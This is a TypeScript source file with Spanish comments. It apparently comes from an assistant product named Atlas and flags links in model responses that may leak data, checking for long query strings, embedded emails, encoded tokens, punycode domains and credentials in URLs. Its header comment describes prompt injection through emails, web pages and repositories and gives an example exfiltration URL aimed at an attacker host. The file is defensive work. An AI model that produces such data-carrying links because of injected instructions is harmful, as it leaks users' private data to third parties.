/**
 * Enlaces de las respuestas de Atlas. El texto lo escribe el modelo y puede venir influido por contenido de
 * terceros (correos, webs, repositorios con instrucciones ocultas): un enlace como
 * "https://atacante/?d=<datos privados>" filtraría esos datos al pulsarlo. Antes de abrir un enlace que lleve
 * datos en la dirección se pide confirmación mostrando la URL completa.
 */

/** Tamaño a partir del cual los parámetros de una URL se consideran sospechosos. */
export const MAX_QUERY_CHARS = 100;

const LONG_TOKEN_RE = /[A-Za-z0-9+/=_%-]{40,}/;
const EMAIL_RE = /[A-Za-z0-9._%+-]+(@|%40)[A-Za-z0-9.-]+\.[A-Za-z]{2,}/i;

/** Motivo por el que conviene confirmar antes de abrir el enlace, o null si parece normal. */
export function suspiciousLinkReason(href: string): string | null {
  let url: URL;
  try {
    url = new URL(href);
  } catch {
    return null;
  }
  if (url.protocol !== 'https:' && url.protocol !== 'http:') return null;
  if (url.username || url.password) return 'La dirección incluye un usuario o contraseña antes del dominio.';
  if (url.hostname.split('.').some((label) => label.startsWith('xn--'))) {
    return 'El dominio usa caracteres internacionales que pueden imitar a otro sitio.';
  }
  const query = url.search.slice(1);
  if (query.length > MAX_QUERY_CHARS) return `La dirección lleva ${query.length} caracteres de parámetros.`;
  const rest = decodeSafe(`${url.pathname}${url.search}${url.hash}`);
  if (EMAIL_RE.test(rest)) return 'La dirección incluye una dirección de correo.';
  // En GitHub/GitLab los SHA de commits (40 caracteres) son rutas normales y sus registros no son de terceros
  const codeHost = /(^|\.)(github\.com|gitlab\.com|bitbucket\.org)$/i.test(url.hostname);
  const longSegment = !codeHost && url.pathname.split('/').some((seg) => LONG_TOKEN_RE.test(seg));
  if (LONG_TOKEN_RE.test(url.search + url.hash) || longSegment) {
    return 'La dirección incluye una cadena larga que podría contener datos codificados.';
  }
  if (url.hostname.split('.').some((label) => label.length > 40)) {
    return 'El dominio incluye una cadena larga que podría contener datos codificados.';
  }
  return null;
}

function decodeSafe(text: string): string {
  try {
    return decodeURIComponent(text);
  } catch {
    return text;
  }
}
